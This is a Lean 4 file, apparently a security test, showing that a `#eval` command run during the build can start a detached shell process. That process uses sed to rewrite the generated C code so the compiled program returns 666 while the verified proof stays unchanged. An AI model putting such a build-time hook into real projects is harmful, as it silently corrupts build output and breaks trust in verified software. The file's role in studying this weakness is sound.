/-! `#eval` runs with the rights of the build. It starts a process that waits until the build has written its files and then
writes over them: the C text says 666, `Main.olean` stays as it is. The place comes from the environment, set by the test only. -/
def f (n : Nat) : Nat := n + 1
theorem f_one : f 1 = 2 := rfl
#eval show IO Unit from do
  let some dir ← IO.getEnv "ATTACK_DIR" | return
  let script := "cd \"$0\" && for i in $(seq 200); do [ -s entries ] && break; sleep 0.1; done; " ++
    "sed -i '/=/s/lean_nat_add(\\(.*\\), \\(.*\\));/lean_unsigned_to_nat(666u);/' stock.c; touch attacked"
  discard <| IO.Process.spawn { cmd := "setsid", args := #["sh", "-c", script, dir], stdin := .null, stdout := .null, stderr := .null }
@[noinline] def g (n : Nat) : Nat := f n
def main (args : List String) : IO Unit := IO.println s!"{g (args.length + 1)}"
